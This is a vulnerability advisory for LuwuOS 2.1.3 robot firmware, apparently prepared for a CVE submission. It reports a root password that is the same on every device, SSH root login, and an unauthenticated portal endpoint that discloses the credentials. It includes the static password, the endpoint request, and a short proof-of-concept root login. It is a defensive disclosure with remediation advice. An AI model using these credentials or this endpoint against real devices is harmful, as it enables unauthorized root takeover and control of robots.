# [CVE-TBD] LuwuDynamics XGO LuwuOS 2.1.3 Hard-coded Root Credentials with Unauthenticated Disclosure

## VulDB Submission Fields

- Vendor: LuwuDynamics
- Product: LuwuOS
- Version or Commit: 2.1.3 (system image luwuos_0829_v_2.1.3.shrink.img, SHA-256 39e154f08d75bdec4c49e359f3d52456e25e9265df85e60c2ca7d71e40e328db)
- Vulnerability: Use of Hard-coded Credentials (CWE-798)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/luwudynamics-luwuos/02-hardcoded-root-credentials
- Description:

```
A use of hard-coded credentials vulnerability was discovered in LuwuDynamics XGO LuwuOS firmware v2.1.3. The factory system image assigns the root account the static password "luwu", identical to the default unprivileged account password and identical on every device provisioned from the same image; the shipped /etc/shadow contains the corresponding yescrypt hash and /etc/ssh/sshd_config sets PermitRootLogin yes while password authentication remains enabled, so SSH accepts a direct root login with that password. The same credentials are also returned for both the root and luwu accounts by the unauthenticated portal API endpoint GET /portal-api/system/ssh in apps/portal/server.py, which is reachable on TCP port 80 without a PIN in the factory configuration, so any host on the device network can obtain working administrator credentials without authentication. Reproduction: GET /portal-api/system/ssh returns {"user":"luwu","password":"luwu"} and an accounts array containing root:luwu; ssh root@<host> with password "luwu" then returns uid=0(root). An attacker on the same network gains complete control of the robot host, including command execution, configuration changes, credential theft, and manipulation of the robot's movement programs. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

Every LuwuOS system image contains the same static password for the root account and enables SSH root login with password authentication. The portal application additionally publishes those credentials over an unauthenticated HTTP endpoint. An attacker on the device network can therefore log in as root without any prior knowledge or interaction.

### Affected Product and Firmware

- Vendor: LuwuDynamics
- Product: XGO LuwuOS (XGO robot dog and wheel-legged robot host system, Raspberry Pi CM4/CM5)
- Version: 2.1.3 (`luwuos_0829_v_2.1.3.shrink.img.gz`, build date 2026-08-29)
- Image SHA-256: `39e154f08d75bdec4c49e359f3d52456e25e9265df85e60c2ca7d71e40e328db`
- Components: `/etc/shadow` (SHA-256 `1005b888a474ffda3568509ff284fbe898634fc84b6c1820cf1f4b8b292f6658`), `/etc/ssh/sshd_config` (SHA-256 `6adcceb1ef90b7ba152120ec31acddd8dab1a743229c21f6f12c63a1d7903a5b`), `/opt/luwu-os/apps/portal/server.py` (SHA-256 `6aae1d232b923d84125b1b0589585a3a8e048d6556424b35daffcd8b53368f09`)

### Vulnerability Details and Root Cause

The image ships a fixed root password. The `/etc/shadow` entry is:

```
root:$y$j9T$B/cpjRwL7BrmGDH6qPW5F0$LMuEjkIHsNh90j1rFpXIv0tw1ZOt2VBwJJ3GeDQ5qO8:20599:0:99999:7:::
```

The hash is a yescrypt (`$y$j9T$`) hash of the literal string `luwu`, verified offline with the system `crypt(3)` implementation. The same password is also assigned to the unprivileged `luwu` account in the same file, and the vendor documentation states that the default password of the `luwu` account is `luwu`; the root account silently shares this value (the legacy `pi` account keeps the separate default password `pi`).

SSH is configured to accept a root login with that password:

```
Include /etc/ssh/sshd_config.d/*.conf
PermitRootLogin yes
KbdInteractiveAuthentication no
UsePAM yes
```

No `PasswordAuthentication no` directive is present in the main configuration and the `sshd_config.d` directory is empty, so the OpenSSH default (`PasswordAuthentication yes`) applies. The image has no SUID restrictions that would prevent the login, and the account has no lock marker in `/etc/shadow`.

The portal backend hard-codes and publishes the credentials:

```python
# SSH credentials (product account, displayed on the home page)
SSH_USER = "luwu"
SSH_PASSWORD = "luwu"

@app.get("/portal-api/system/ssh")
def system_ssh():
    """SSH connection information (product credentials, displayed on the home page)."""
    info = get_device_info()
    hostname = info.get("hostname", "")
    return jsonify({
        "host": f"{hostname}.local" if hostname else "",
        "ip": info.get("ip", ""),
        "user": SSH_USER,
        "password": SSH_PASSWORD,
        "accounts": [
            {"user": "root", "password": SSH_PASSWORD},
            {"user": SSH_USER, "password": SSH_PASSWORD},
        ],
    })
```

The portal PIN is optional and disabled on the factory image (the file `/opt/luwu-os/apps/portal/.portal_pin` is absent), so the endpoint responds to any client that can reach TCP port 80 through nginx.

### Vulnerable Component / Function / Call Chain

```
nginx :80  /portal-api/system/ssh
  -> apps/portal/server.py system_ssh()
     -> returns {"accounts":[{"user":"root","password":"luwu"}, ...]}

sshd :22  (PermitRootLogin yes, password authentication)
  -> /etc/shadow root hash for "luwu"
     -> root shell
```

### Authentication Requirements and Attack Conditions

- Reading the credentials requires no authentication in the factory configuration; the portal PIN is not set.
- Logging in requires only network reachability to TCP port 22 and the static password.
- No user interaction is required; the credentials are constant across devices built from the same image.

### Proof of Concept and Reproduction

Tested against the vendor image running in an isolated aarch64 emulation environment, with the vendor `sshd` and the vendor portal service started from the image.

Step 1 — obtain the credentials without authentication (raw request in `poc-request.txt`):

```
GET /portal-api/system/ssh HTTP/1.1
Host: <host>
```

```
{"accounts":[{"password":"luwu","user":"root"},{"password":"luwu","user":"luwu"}],
 "host":"<host>.local","ip":"<ip>","password":"luwu","user":"luwu"}
```

Step 2 — log in as root over SSH (`poc.sh`):

```
$ ssh root@<host>
root@<host>'s password: luwu
# id
uid=0(root) gid=0(root) groups=0(root)
```

The login succeeds with `PreferredAuthentications=password`, which confirms that the password is accepted for the root account and that no additional factor is required.

### Observed Results and Evidence

- The unauthenticated portal request returned both account names and the password.
- The shipped root hash was reproduced offline from the password `luwu`.
- `sshd` on the vendor image accepted `root` with password `luwu` and executed `id` as `uid=0(root)`.
- The account list from the portal matched the accounts present in `/etc/passwd` and `/etc/shadow`.

### Security Impact

Any host with network access to the robot can authenticate as root. Root access allows persistent compromise (SSH keys, services, cron), theft of stored AI provider API keys and robot data, modification of the robot's control software, and direct actuation of the robot through its serial protocol. Because the credential is static and shared, a single leaked image or a single compromised device exposes every device of the same build.

### CWE and CVSS Vector

- CWE-798: Use of Hard-coded Credentials
- Related weaknesses: CWE-306 (Missing Authentication for Critical Function), CWE-200 (Exposure of Sensitive Information), CWE-1392 (Use of Default Credentials)
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 8.8

### Related CVEs / Novelty Analysis

No CVE or public advisory describes hard-coded credentials in LuwuOS or the XGO product line. NVD keyword searches for `Luwu`, `LuwuDynamics`, `LuwuOS`, `XGO`, `xgo-blockly`, and `xgorobot` returned no matching entry, and no GitHub Security Advisory covers this component. The hard-coded root account is a distinct root cause from the unauthenticated services in LUWUOS-F2 and the update channel issue in LUWUOS-F1; fixing the authentication of the Blockly service does not change the SSH credential.

### Suggested Remediation

- Generate a unique root password per device at first boot (for example from the device serial number and a random seed) and never ship a shared hash.
- Disable password authentication for SSH and disable `PermitRootLogin`; rely on per-device keys installed during provisioning.
- Remove the credential values from the portal API response and display only the account name, or require the portal PIN.
- Force a password change on first login and document the procedure.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (`CVE-TBD`). This directory is the public advisory.
